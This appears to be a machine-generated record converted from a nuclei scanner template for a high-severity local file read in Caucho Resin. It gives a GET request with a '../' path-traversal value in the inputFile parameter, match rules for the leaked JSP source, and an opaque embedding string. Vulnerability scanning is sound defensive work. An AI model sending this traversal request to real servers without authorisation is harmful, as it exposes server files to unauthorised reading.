# Slot: fccbf81cc5d804c8
## Domain
security/nuclei/high

## Invariant
Caucho Resin LFR

## Context
tags: resin, caucho, lfr, vuln
cwe: 
provenance: nuclei-templates/http/vulnerabilities/other/resin-inputfile-fileread.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/resin-doc/resource/tutorial/jndi-appconfig/test?inputFile=../../../../../index.jsp']

## Gate
- status part=body values=[200] cond=or
- word part=body values=['%@ page session="false" import="com.caucho.vfs.*, com.caucho.server.webapp.*" %'] cond=or

## Embedding
8vPp/Afb/wnq/QX5EA8FCesN/PEUAwIB+Q4CBQ/FAAT67wYF9PcBABMB8/oE//7/EREQ+P8M+PMW+goWAiDHDfgG+ADoD/r1/hcWCQf29g73Ce7++QT8EA0U6QAeCtj6DwABf+kA//4b/vfw+AgQ8Qzd/+8E//kD/gIO/RIDAxATHv36E//5EwvdDvsFAPX9/gHlDPH5/jHkC/ELEwT/DgTt/B797/ERAu73CwHy+Qf9AwUa8wbqHwf35fX+EPAC9xj/APUEBvIZFQEK6gb98gf98goNAOr2/AEP+Pvr7Y4K8AT16f4H8AsOIOnj/O8c7+wS8vPqCgQJLQkE+AUICPYM+e8LDQn7+fbtEAHvAAvwDRIBDhf86BL75gwJEvj4+//xGfwBDgD/Cwrz+f4HGP4c9gYZ/QAhBgD6AO8e+ZkEIAvv/wrg6wryFvkD/BkD+wbn7+41Cf338gfzAfIRFgAGFPL/9Pv2G+H0AOcD9BEBBw77Awr9APAECQ8PABTu

## Metadata
- source: marked
- severity: high
